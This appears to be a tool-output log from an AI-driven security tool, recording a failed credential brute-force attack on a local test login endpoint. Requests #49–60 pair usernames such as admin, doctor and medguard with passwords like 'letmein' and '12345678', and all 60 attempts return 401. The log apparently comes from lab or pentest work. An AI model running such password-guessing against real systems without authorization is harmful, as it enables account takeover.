HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #49 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 30ms
request #49 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 41

{"username":"admin","password":"letmein"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3464923685.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #50 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 30ms
request #50 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 42

{"username":"doctor","password":"letmein"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3754694154.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #51 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 51ms
request #51 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 41

{"username":"nurse","password":"letmein"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4006896310.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #52 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 53ms
request #52 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 40

{"username":"user","password":"letmein"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-871053130.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #53 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 36ms
request #53 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 40

{"username":"test","password":"letmein"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-809141910.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #54 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 27ms
request #54 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 44

{"username":"medguard","password":"letmein"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2510918612.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #55 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 35ms
request #55 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 42

{"username":"admin","password":"12345678"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2208255628.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #56 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 30ms
request #56 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 43

{"username":"doctor","password":"12345678"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1799577005.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #57 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 26ms
request #57 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 42

{"username":"nurse","password":"12345678"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3319584527.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #58 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 26ms
request #58 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 41

{"username":"user","password":"12345678"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-585448755.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #59 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 23ms
request #59 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 41

{"username":"test","password":"12345678"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3516590416.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

--- Request #60 ---
URL: http://127.0.0.1:5003/login
Path: /login
HTTPS: false
Status: 401
Size: 34 bytes
Duration: 26ms
request #60 packet (preview):
POST /login HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 45

{"username":"medguard","password":"12345678"}
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1447458286.txt
Response:
HTTP/1.1 401 UNAUTHORIZED
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Mon, 30 Nov 2026 07:25:12 GMT
Content-Type: application/json
Connection: close
Content-Length: 34

{"message":"Invalid credentials"}

Regexp Match: not found

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /login | 401 | 34 | 35ms | 
2 | /login | 401 | 34 | 41ms | 
3 | /login | 401 | 34 | 45ms | 
4 | /login | 401 | 34 | 58ms | 
5 | /login | 401 | 34 | 51ms | 
6 | /login | 401 | 34 | 27ms | 
7 | /login | 401 | 34 | 33ms | 
8 | /login | 401 | 34 | 26ms | 
9 | /login | 401 | 34 | 47ms | 
10 | /login | 401 | 34 | 51ms | 
11 | /login | 401 | 34 | 25ms | 
12 | /login | 401 | 34 | 39ms | 
13 | /login | 401 | 34 | 44ms | 
14 | /login | 401 | 34 | 29ms | 
15 | /login | 401 | 34 | 23ms | 
16 | /login | 401 | 34 | 18ms | 
17 | /login | 401 | 34 | 37ms | 
18 | /login | 401 | 34 | 31ms | 
19 | /login | 401 | 34 | 44ms | 
20 | /login | 401 | 34 | 37ms | 
21 | /login | 401 | 34 | 64ms | 
22 | /login | 401 | 34 | 30ms | 
23 | /login | 401 | 34 | 46ms | 
24 | /login | 401 | 34 | 43ms | 
25 | /login | 401 | 34 | 34ms | 
26 | /login | 401 | 34 | 31ms | 
27 | /login | 401 | 34 | 38ms | 
28 | /login | 401 | 34 | 43ms | 
29 | /login | 401 | 34 | 43ms | 
30 | /login | 401 | 34 | 57ms | 
31 | /login | 401 | 34 | 38ms | 
32 | /login | 401 | 34 | 29ms | 
33 | /login | 401 | 34 | 30ms | 
34 | /login | 401 | 34 | 32ms | 
35 | /login | 401 | 34 | 35ms | 
36 | /login | 401 | 34 | 29ms | 
37 | /login | 401 | 34 | 33ms | 
38 | /login | 401 | 34 | 35ms | 
39 | /login | 401 | 34 | 42ms | 
40 | /login | 401 | 34 | 28ms | 
41 | /login | 401 | 34 | 29ms | 
42 | /login | 401 | 34 | 20ms | 
43 | /login | 401 | 34 | 20ms | 
44 | /login | 401 | 34 | 23ms | 
45 | /login | 401 | 34 | 37ms | 
46 | /login | 401 | 34 | 44ms | 
47 | /login | 401 | 34 | 37ms | 
48 | /login | 401 | 34 | 39ms | 
49 | /login | 401 | 34 | 30ms | 
50 | /login | 401 | 34 | 30ms | 
51 | /login | 401 | 34 | 51ms | 
52 | /login | 401 | 34 | 53ms | 
53 | /login | 401 | 34 | 36ms | 
54 | /login | 401 | 34 | 27ms | 
55 | /login | 401 | 34 | 35ms | 
56 | /login | 401 | 34 | 30ms | 
57 | /login | 401 | 34 | 26ms | 
58 | /login | 401 | 34 | 26ms | 
59 | /login | 401 | 34 | 23ms | 
60 | /login | 401 | 34 | 26ms | 

[info] multi-packet summary: requests=60, sent=60, responses=60, filtered=0, errors=0, status=map[401:60]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/5_do_http_request_login_bruteforce_retry/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/5_do_http_request_login_bruteforce_retry/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/5_do_http_request_login_bruteforce_retry/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/5_do_http_request_login_bruteforce_retry/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/5_do_http_request_login_bruteforce_retry/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/5_do_http_request_login_bruteforce_retry/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/8_session_20261130_e119d/task_react-http1270015003a_web_applicatio-3MoimGcC/tool_calls/5_do_http_request_login_bruteforce_retry/manifest.json)
